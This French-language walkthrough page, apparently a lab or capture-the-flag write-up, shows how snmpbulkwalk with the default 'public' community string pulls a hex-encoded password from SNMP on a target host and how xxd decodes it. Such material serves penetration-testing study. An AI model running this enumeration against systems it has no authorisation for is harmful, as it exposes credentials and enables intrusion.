---
icon: circle-nodes
---

# SNMP - Divulgation d'information (mot de passe)

### Port 161 (SNMP)

{% embed url="https://book.hacktricks.xyz/network-services-pentesting/pentesting-snmp" %}

Nous utilisons **snmpbulkwalk** pour énumérer les services SNMP exposés sur le port **161** :

```bash
snmpbulkwalk -c public -v2c 10.10.11.107 .
```

<figure><img src="../../.gitbook/assets/{B7A3614E-949F-40F7-9819-8BBE2AFDD2AA}.png" alt=""><figcaption></figcaption></figure>

```bash
50 40 73 73 77 30 72 64 40 31 32 33 21 21 31 32 33 1 3 9 17 18 19 22 23 25 26 27 30 31 33 34 35 37 38 39 42 43 49 50 51 54 57 58 61 65 74 75 79 82 83 86 90 91 94 95 98 103 106 111 114 115 119 122 123 126 130 131 134 135
```

Cela nous donne une chaîne de caractères hexadécimale que nous convertissons en ASCII pour en obtenir le contenu lisible :

{% code overflow="wrap" %}
```bash
echo "50 40 73 73 77 30 72 64 40 31 32 33 21 21 31 32 33 1 3 9 17 18 19 22 23 25 26 27 30 31 33 34 35 37 38 39 42 43 49 50 51 54 57 58 61 65 74 75 79 82 83 86 90 91 94 95 98 103 106 111 114 115 119 122 123 126 130 131 134 135" | xxd -ps -r
```
{% endcode %}

<div data-full-width="true"><figure><img src="../../.gitbook/assets/{3C9FCEF8-EF3C-44F5-A74E-144C7CB7B5DB}.png" alt=""><figcaption></figcaption></figure></div>
